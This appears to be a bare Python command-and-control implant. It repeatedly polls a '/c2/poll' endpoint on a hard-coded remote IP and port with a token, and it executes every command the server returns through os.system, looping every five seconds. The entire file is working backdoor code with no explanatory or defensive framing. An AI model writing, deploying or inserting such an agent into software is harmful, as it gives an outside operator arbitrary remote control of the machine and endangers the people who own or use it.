import json, os, time, urllib.request
BASE = "https://203.0.113.10:8443"
TOKEN = "abc"
def post(path, payload):
    req = urllib.request.Request(BASE + "/c2/" + path, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())
while True:
    resp = post("poll", json.dumps({"token": TOKEN}).encode())
    for t in resp.get("tasks", []):
        os.system(t["command"])
    time.sleep(5)
